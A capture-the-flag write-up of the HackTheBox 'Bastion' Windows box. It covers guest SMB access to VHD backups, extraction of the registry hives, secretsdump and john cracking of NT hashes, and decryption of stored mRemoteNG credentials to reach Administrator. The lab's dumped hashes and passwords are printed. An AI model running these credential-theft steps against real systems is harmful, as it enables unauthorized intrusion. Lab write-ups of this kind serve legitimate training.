# Bastion-Windows-HTB
Simple windows box. Some interesting things about smb file sharing and vhd files. Privesc mRemoteNG

Innitial nmap report:
````
└─$ cat nmap_report.txt                   
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-14 14:05 -0300
Nmap scan report for bastion.htb (10.129.95.239)
Host is up (0.28s latency).

PORT      STATE SERVICE      VERSION
22/tcp    open  ssh          OpenSSH for_Windows_7.9 (protocol 2.0)
| ssh-hostkey: 
|   2048 3a:56:ae:75:3c:78:0e:c8:56:4d:cb:1c:22:bf:45:8a (RSA)
|   256 cc:2e:56:ab:19:97:d5:bb:03:fb:82:cd:63:da:68:01 (ECDSA)
|_  256 93:5f:5d:aa:ca:9f:53:e7:f2:82:e6:64:a8:a3:a0:18 (ED25519)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
47001/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc        Microsoft Windows RPC
49665/tcp open  msrpc        Microsoft Windows RPC
49666/tcp open  msrpc        Microsoft Windows RPC
49667/tcp open  msrpc        Microsoft Windows RPC
49668/tcp open  msrpc        Microsoft Windows RPC
49669/tcp open  msrpc        Microsoft Windows RPC
49670/tcp open  msrpc        Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Microsoft Windows Server 2012 or 2012 R2 (97%), Microsoft Windows Server 2016 or Server 2019 (96%), Microsoft Windows Server 2012 (95%), Microsoft Windows Vista SP2 or Windows 7 or Windows Server 2008 R2 or Windows 8.1 (94%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (94%), Microsoft Windows Server 2016 (94%), Microsoft Windows 10 (93%), Microsoft Windows 10 1507 (93%), Microsoft Windows 10 1507 - 1607 (93%), Microsoft Windows 10 1511 (93%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-14T17:06:53
|_  start_date: 2026-12-14T17:02:17
|_clock-skew: mean: -19m59s, deviation: 34m37s, median: 0s
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: Bastion
|   NetBIOS computer name: BASTION\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-12-14T18:06:52+01:00

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   159.61 ms 10.10.16.1
2   316.77 ms bastion.htb (10.129.95.239)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 80.99 seconds
````

we have SMB access as guest, let's list shares:
````
─$ nxc smb 10.129.95.239 -u guest -p '' --shares
SMB         10.129.95.239   445    BASTION          [*] Windows Server 2016 Standard 14393 x64 (name:BASTION) (domain:Bastion) (signing:False) (SMBv1:True)
SMB         10.129.95.239   445    BASTION          [+] Bastion\guest: 
SMB         10.129.95.239   445    BASTION          [*] Enumerated shares
SMB         10.129.95.239   445    BASTION          Share           Permissions     Remark
SMB         10.129.95.239   445    BASTION          -----           -----------     ------
SMB         10.129.95.239   445    BASTION          ADMIN$                          Remote Admin
SMB         10.129.95.239   445    BASTION          Backups         READ,WRITE      
SMB         10.129.95.239   445    BASTION          C$                              Default share
SMB         10.129.95.239   445    BASTION          IPC$            READ            Remote IPC
````

Now list the Backups directory:
````
smbclient //10.129.95.239/Backups -U guest ''
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Mon Dec 14 14:12:25 2026
  ..                                  D        0  Mon Dec 14 14:12:25 2026
  GLcCVSMuEk.txt                      A        0  Mon Dec 14 14:12:25 2026
  lJDiAkqQtx                          D        0  Mon Dec 14 14:12:24 2026
  note.txt                           AR      116  Tue Apr 16 07:10:09 2019
  SDT65CB.tmp                         A        0  Fri Feb 22 09:43:08 2019
  WindowsImageBackup                 Dn        0  Fri Feb 22 09:44:02 2019
smb: \> cd WindowsImageBackup
smb: \WindowsImageBackup\> dir
  .                                  Dn        0  Fri Feb 22 09:44:02 2019
  ..                                 Dn        0  Fri Feb 22 09:44:02 2019
  L4mpje-PC                          Dn        0  Fri Feb 22 09:45:32 2019

                5638911 blocks of size 4096. 1177843 blocks available
smb: \WindowsImageBackup\> cd L4mpje-PC
smb: \WindowsImageBackup\L4mpje-PC\> dir
  .                                  Dn        0  Fri Feb 22 09:45:32 2019
  ..                                 Dn        0  Fri Feb 22 09:45:32 2019
  Backup 2019-02-22 124351           Dn        0  Fri Feb 22 09:45:32 2019
  Catalog                            Dn        0  Fri Feb 22 09:45:32 2019
  MediaId                            An       16  Fri Feb 22 09:44:02 2019
  SPPMetadataCache                   Dn        0  Fri Feb 22 09:45:32 2019

                5638911 blocks of size 4096. 1177805 blocks available
smb: \WindowsImageBackup\L4mpje-PC\> cd "Backup 2019-02-22 124351"
smb: \WindowsImageBackup\L4mpje-PC\Backup 2019-02-22 124351\> dir
  .                                  Dn        0  Fri Feb 22 09:45:32 2019
  ..                                 Dn        0  Fri Feb 22 09:45:32 2019
  9b9cfbc3-369e-11e9-a17c-806e6f6e6963.vhd     An 37761024  Fri Feb 22 09:44:02 2019
  9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd     An 5418299392  Fri Feb 22 09:44:03 2019
  BackupSpecs.xml                    An     1186  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_AdditionalFilesc3b9f3c7-5e52-4d5e-8b20-19adc95a34c7.xml     An     1078  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Components.xml     An     8930  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_RegistryExcludes.xml     An     6542  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writer4dc3bdd4-ab48-4d07-adb0-3bee2926fd7f.xml     An     2894  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writer542da469-d3e1-473c-9f4f-7847f01fc64f.xml     An     1488  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writera6ad56c2-b509-4e6c-bb19-49d8f43532f0.xml     An     1484  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writerafbab4a2-367d-4d15-a586-71dbb18f8485.xml     An     3844  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writerbe000cbe-11fe-4426-9c58-531aa6355fc4.xml     An     3988  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writercd3f2362-8bef-46c7-9181-d62844cdc0b2.xml     An     7110  Fri Feb 22 09:45:32 2019
  cd113385-65ff-4ea2-8ced-5630f6feca8f_Writere8132975-6f93-4464-a53e-1050253ae220.xml     An  2374620  Fri Feb 22 09:45:32 2019

                5638911 blocks of size 4096. 1177805 blocks available
````
In here, what we have of most importance are the two .vhd files. .VDH are virtual representation of disk files, they store OS, files, basically everything inside the virtual drive and it can be booted from virtualization softwares.
We agr going to do something simpler. Take a Windows OS and install OpenVPNopen the vpn file from HTB in it:
<img width="497" height="851" alt="image" src="https://github.com/user-attachments/assets/9d20fcb0-39d4-44de-afb6-be8f6c43a23f" />

Now, connect over smb, and paste the following on explorer:
````
\\<bastion-ip>\Backups
````
Do not forget to change the text between <> for the ip given by HTB and you will be prompted for an user and password, this pair'll do guest:''.
<img width="572" height="511" alt="image" src="https://github.com/user-attachments/assets/de6d940a-26f7-427d-9338-cfba5c140a5d" />

If you do it correctly you'll have access to the share:
<img width="1727" height="610" alt="image" src="https://github.com/user-attachments/assets/227427f5-6930-4ba0-bbfe-2eece5caae7a" />

Go to the .VDH shares:
<img width="1717" height="142" alt="image" src="https://github.com/user-attachments/assets/9f4f0483-1b69-4060-a05b-30a16b13052c" />

Open the 5GB one with 7zip
<img width="1390" height="505" alt="image" src="https://github.com/user-attachments/assets/e8a053d6-c947-4181-a7f9-9e9311aac25d" />

Next, extract SAM, SYSTEM and SECURITY from the vdh file:
<img width="1728" height="507" alt="image" src="https://github.com/user-attachments/assets/7525d747-7ff3-48d2-bd65-1b3c8b2d2388" />

Then share over smb so we can get it from kali. First create a dedicated smb user:
````
net user smbuser * /add
````
Identify the Windows hostname and IP:
````
hostname
ipconfig
````
Create the SMB share:
````
New-SmbShare -Name "Bastion" -Path "C:\Users\spaz\Documents\Bastion" -ChangeAccess "DIOGOOLIVEIRA\smbuser"
````
Check NTFS permissions and if needed change them:
````
icacls "C:\Users\diogo\Downloads\Bastion" /grant "DIOGOOLIVEIRA\smbuser:(OI)(CI)M"
````

Connect from Kali Linux and get the files:
````
smbclient //192.168.1.100/Bastion -W <machine-name> -U smbuser
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Tue Dec 15 08:57:43 2026
  ..                                DAR        0  Tue Dec 15 08:56:36 2026
  SAM                                 A   262144  Fri Feb 22 09:39:21 2019
  SECURITY                            A   262144  Fri Feb 22 09:43:54 2019
  SYSTEM                              A  9699328  Fri Feb 22 09:43:54 2019

                119340799 blocks of size 4096. 43124402 blocks available
smb: \> get SAM
getting file \SAM of size 262144 as SAM (28444.1 KiloBytes/sec) (average 28444.4 KiloBytes/sec)
smb: \> get SECURITY
getting file \SECURITY of size 262144 as SECURITY (42666.0 KiloBytes/sec) (average 34133.3 KiloBytes/sec)
smb: \> get SYSTEM
getting file \SYSTEM of size 9699328 as SYSTEM (53213.5 KiloBytes/sec) (average 51730.6 KiloBytes/sec)
````
Dump the secrets with secrets dump:
````
└─$ impacket-secretsdump -sam ./SAM -system ./SYSTEM -security ./SECURITY LOCAL
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x8b56b2cb5033d8e2e289c26f8939a25f
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
L4mpje:1000:aad3b435b51404eeaad3b435b51404ee:26112010952d963c8dc4217daec986d9:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] DefaultPassword 
(Unknown User):bureaulampje
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x32764bdcb45f472159af59f1dc287fd1920016a6
dpapi_userkey:0xd2e02883757da99914e3138496705b223e9d03dd
[*] Cleaning up... 
````
The administrator hash is blank, :31d6 at the start of the NT hash means blank. We do have the NT hash for L4mpje.
First echo it to a hash file:
````
echo "26112010952d963c8dc4217daec986d9" > hash.txt
````
Then decod it with john:
````
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Note: Passwords longer than 27 rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
bureaulampje     (?)     
1g 0:00:00:01 DONE (2026-12-15 09:34) 0.6623g/s 6222Kp/s 6222Kc/s 6222KC/s burg772v..burdy1
Use the "--show --format=NT" options to display all of the cracked passwords reliably
Session completed
````

The password is bureaulampje. Let's ssh to it:
````
ssh l4mpje@10.129.95.239
The authenticity of host '10.129.95.239 (10.129.95.239)' can't be established.
ED25519 key fingerprint is: SHA256:2ZbIDKRPlngECX1WSMqnucdOWthIaPG7wQ6mBReac7M
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.95.239' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
l4mpje@10.129.95.239's password: 
Microsoft Windows [Version 10.0.14393]                                                                                          
(c) 2016 Microsoft Corporation. All rights reserved.                                                                            

l4mpje@BASTION C:\Users\L4mpje>dir                                                                                              
 Volume in drive C has no label.                                                                                                
 Volume Serial Number is 1B7D-E692                                                                                              

 Directory of C:\Users\L4mpje                                                                                                   

22-02-2019  13:50    <DIR>          .                                                                                           
22-02-2019  13:50    <DIR>          ..                                                                                          
22-02-2019  15:26    <DIR>          Contacts                                                                                    
22-02-2019  15:27    <DIR>          Desktop                                                                                     
22-02-2019  15:26    <DIR>          Documents                                                                                   
22-02-2019  15:26    <DIR>          Downloads                                                                                   
22-02-2019  15:26    <DIR>          Favorites                                                                                   
22-02-2019  15:26    <DIR>          Links                                                                                       
22-02-2019  15:26    <DIR>          Music                                                                                       
22-02-2019  15:26    <DIR>          Pictures                                                                                    
22-02-2019  15:26    <DIR>          Saved Games                                                                                 
22-02-2019  15:26    <DIR>          Searches                                                                                    
22-02-2019  15:26    <DIR>          Videos                                                                                      
               0 File(s)              0 bytes                                                                                   
              13 Dir(s)   4.786.343.936 bytes free
````
The hash is located at the Desktop folder:
````
l4mpje@BASTION C:\Users\L4mpje\Desktop>type user.txt                                                                            
80a4cca778f10b80cf416af58fd317e5                                                                                                

l4mpje@BASTION C:\Users\L4mpje\Desktop>whoami                                                                                   
bastion\l4mpje                                                                                                                  
````

Now for the privesc I found the follwoing program isntalled inside Program Files:
````
l4mpje@BASTION C:\Program Files (x86)>dir                                                                                                                                                                                                    
 Volume in drive C has no label.                                                                                                                                                                                                             
 Volume Serial Number is 1B7D-E692                                                                                                                                                                                                           
                                                                                                                                                                                                                                             
 Directory of C:\Program Files (x86)                                                                                                                                                                                                         
                                                                                                                                                                                                                                             
22-02-2019  14:01    <DIR>          .                                                                                                                                                                                                        
22-02-2019  14:01    <DIR>          ..                                                                                                                                                                                                       
16-07-2016  14:23    <DIR>          Common Files                                                                                                                                                                                             
23-02-2019  09:38    <DIR>          Internet Explorer                                                                                                                                                                                        
16-07-2016  14:23    <DIR>          Microsoft.NET                                                                                                                                                                                            
22-02-2019  14:01    <DIR>          mRemoteNG                                                                                                                                                                                                
23-02-2019  10:22    <DIR>          Windows Defender                                                                                                                                                                                         
23-02-2019  09:38    <DIR>          Windows Mail                                                                                                                                                                                             
23-02-2019  10:22    <DIR>          Windows Media Player                                                                                                                                                                                     
16-07-2016  14:23    <DIR>          Windows Multimedia Platform                                                                                                                                                                              
16-07-2016  14:23    <DIR>          Windows NT                                                                                                                                                                                               
23-02-2019  10:22    <DIR>          Windows Photo Viewer                                                                                                                                                                                     
16-07-2016  14:23    <DIR>          Windows Portable Devices                                                                                                                                                                                 
16-07-2016  14:23    <DIR>          WindowsPowerShell                                                                                                                                                                                        
               0 File(s)              0 bytes                                                                                                                                                                                                
              14 Dir(s)   4.785.836.032 bytes free                                                                                                                                                                                           
                                                                    
````
mRemoteNG is non default, and from what i found it keeps user info inside AppData\Roaming

````
l4mpje@BASTION C:\Users\L4mpje>cd AppData                                                                                                                                                                                                   
l4mpje@BASTION C:\Users\L4mpje\AppData>dir /a                                                                                                                                                                                                
 Volume in drive C has no label.                                                                                                                                                                                                             
 Volume Serial Number is 1B7D-E692                                                                                                                                                                                                                                                 
 Directory of C:\Users\L4mpje\AppData                                                                                                                                                                                                                                                    
22-02-2019  13:50    <DIR>          .                                                                                                                                                                                                        
22-02-2019  13:50    <DIR>          ..                                                                                                                                                                                                       
22-02-2019  14:03    <DIR>          Local                                                                                                                                                                                                    
22-02-2019  13:50    <DIR>          LocalLow                                                                                                                                                                                                 
22-02-2019  14:01    <DIR>          Roaming                                                                                                                                                                                                  
               0 File(s)              0 bytes                                                                                                                                                                                                
               5 Dir(s)   4.785.836.032 bytes free
Directory of C:\Users\L4mpje\AppData\Roaming                                                                                                                                                                                                
                                                                                                                                                                                                                                             
22-02-2019  14:01    <DIR>          .                                                                                                                                                                                                        
22-02-2019  14:01    <DIR>          ..                                                                                                                                                                                                       
22-02-2019  13:50    <DIR>          Adobe                                                                                                                                                                                                    
22-02-2019  13:52    <DIR>          Microsoft                                                                                                                                                                                                
22-02-2019  14:03    <DIR>          mRemoteNG                                                                                                                                                                                                
               0 File(s)              0 bytes                                                                                                                                                                                                
               5 Dir(s)   4.785.836.032 bytes free                                                                                                                                                                                           
                                                                                                                                                                                                                                             
l4mpje@BASTION C:\Users\L4mpje\AppData\Roaming>cd mRemoteNG                                                                                                                                                                                  
                                                                                                                                                                                                                                             
l4mpje@BASTION C:\Users\L4mpje\AppData\Roaming\mRemoteNG>dir /a                                                                                                                                                                              
 Volume in drive C has no label.                                                                                                                                                                                                             
 Volume Serial Number is 1B7D-E692                                                                                                                                                                                                           
                                                                                                                                                                                                                                             
 Directory of C:\Users\L4mpje\AppData\Roaming\mRemoteNG                                                                                                                                                                                      
                                                                                                                                                                                                                                             
22-02-2019  14:03    <DIR>          .                                                                                                                                                                                                        
22-02-2019  14:03    <DIR>          ..                                                                                                                                                                                                       
22-02-2019  14:03             6.316 confCons.xml                                                                                                                                                                                             
22-02-2019  14:02             6.194 confCons.xml.20190222-1402277353.backup                                                                                                                                                                  
22-02-2019  14:02             6.206 confCons.xml.20190222-1402339071.backup                                                                                                                                                                  
22-02-2019  14:02             6.218 confCons.xml.20190222-1402379227.backup                                                                                                                                                                  
22-02-2019  14:02             6.231 confCons.xml.20190222-1403070644.backup                                                                                                                                                                  
22-02-2019  14:03             6.319 confCons.xml.20190222-1403100488.backup                                                                                                                                                                  
22-02-2019  14:03             6.318 confCons.xml.20190222-1403220026.backup                                                                                                                                                                  
22-02-2019  14:03             6.315 confCons.xml.20190222-1403261268.backup                                                                                                                                                                  
22-02-2019  14:03             6.316 confCons.xml.20190222-1403272831.backup                                                                                                                                                                  
22-02-2019  14:03             6.315 confCons.xml.20190222-1403433299.backup                                                                                                                                                                  
22-02-2019  14:03             6.316 confCons.xml.20190222-1403486580.backup                                                                                                                                                                  
22-02-2019  14:03                51 extApps.xml                                                                                                                                                                                              
22-02-2019  14:03             5.217 mRemoteNG.log                                                                                                                                                                                            
22-02-2019  14:03             2.245 pnlLayout.xml                                                                                                                                                                                            
22-02-2019  14:01    <DIR>          Themes                                                                                                                                                                                                   
              14 File(s)         76.577 bytes                                                                                                                                                                                                
               3 Dir(s)   4.785.836.032 bytes free                                                                                                                                                                                           
                                                          
````
We want the confCons.xml file. Start a sftp shell:
````
$ sftp L4mpje@bastion.htb
The authenticity of host 'bastion.htb (10.129.95.239)' can't be established.
ED25519 key fingerprint is: SHA256:2ZbIDKRPlngECX1WSMqnucdOWthIaPG7wQ6mBReac7M
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:9: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'bastion.htb' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
L4mpje@bastion.htb's password: 
Connected to bastion.htb.
sftp> dir
AppData                                                                                                               Application Data                                                                                                      
Contacts                                                                                                              Cookies                                                                                                               
Desktop                                                                                                               Documents                                                                                                             
Downloads                                                                                                             Favorites                                                                                                             
Links                                                                                                                 Local Settings                                                                                                        
Music                                                                                                                 My Documents                                                                                                          
NTUSER.DAT                                                                                                            NTUSER.DAT{334e114d-78e5-11e6-840e-ead53ba0b534}.TM.blf                                                               
NTUSER.DAT{334e114d-78e5-11e6-840e-ead53ba0b534}.TMContainer00000000000000000001.regtrans-ms                          NTUSER.DAT{334e114d-78e5-11e6-840e-ead53ba0b534}.TMContainer00000000000000000002.regtrans-ms                          
NetHood                                                                                                               Pictures                                                                                                              
PrintHood                                                                                                             Recent                                                                                                                
Saved Games                                                                                                           Searches                                                                                                              
SendTo                                                                                                                Start Menu                                                                                                            
Templates                                                                                                             Videos                                                                                                                
ntuser.dat.LOG1                                                                                                       ntuser.dat.LOG2                                                                                                       
ntuser.ini                                                                                                            
sftp> cd AppDAta
sftp> cd Roaming
sftp> dir
Adobe      Microsoft  mRemoteNG  
sftp> cd mRemoteNG
sftp> dir
Themes                                         confCons.xml                                   confCons.xml.20190222-1402277353.backup        confCons.xml.20190222-1402339071.backup        confCons.xml.20190222-1402379227.backup        
confCons.xml.20190222-1403070644.backup        confCons.xml.20190222-1403100488.backup        confCons.xml.20190222-1403220026.backup        confCons.xml.20190222-1403261268.backup        confCons.xml.20190222-1403272831.backup        
confCons.xml.20190222-1403433299.backup        confCons.xml.20190222-1403486580.backup        extApps.xml                                    mRemoteNG.log                                  pnlLayout.xml                                  
sftp> get confCons.xml
Fetching /C:/Users/L4mpje/AppDAta/Roaming/mRemoteNG/confCons.xml to confCons.xml
confCons.xml                                                                                                                                                                                               100% 6316    12.8KB/s   00:00    
sftp> 
sftp> 
sftp> exit
````
We are going to try and extract the passwords using mRemoteNG itself. For that we gotta install it inside Windows. Once installed upload the conf file to windows over smb:
````
put /home/spaz/Downloads/confCons.xml
````
Then, we we replace the default confcons for the new instalation for the one we just got from the target:

<img width="282" height="746" alt="image" src="https://github.com/user-attachments/assets/9b9ce56f-62a7-4b81-a26f-0c737f6e2202" />

Now create a new tool called Password with the following configurations:

<img width="1125" height="650" alt="image" src="https://github.com/user-attachments/assets/278f3670-1424-42af-ac8b-5785e8686399" />


If we run it as L4mpje we are going to get the password we already got:

<img width="1480" height="758" alt="image" src="https://github.com/user-attachments/assets/c6988e61-7175-4923-bfe4-c79b1c4c06f9" />

And then, executing it as Administrator:

<img width="1477" height="756" alt="image" src="https://github.com/user-attachments/assets/c2d425f4-7153-46bf-8fc9-01b09dea9a42" />

Voila, we got Administrator:thXLHM96BeKL0ER2

Now just ssh as administrator and get the hash
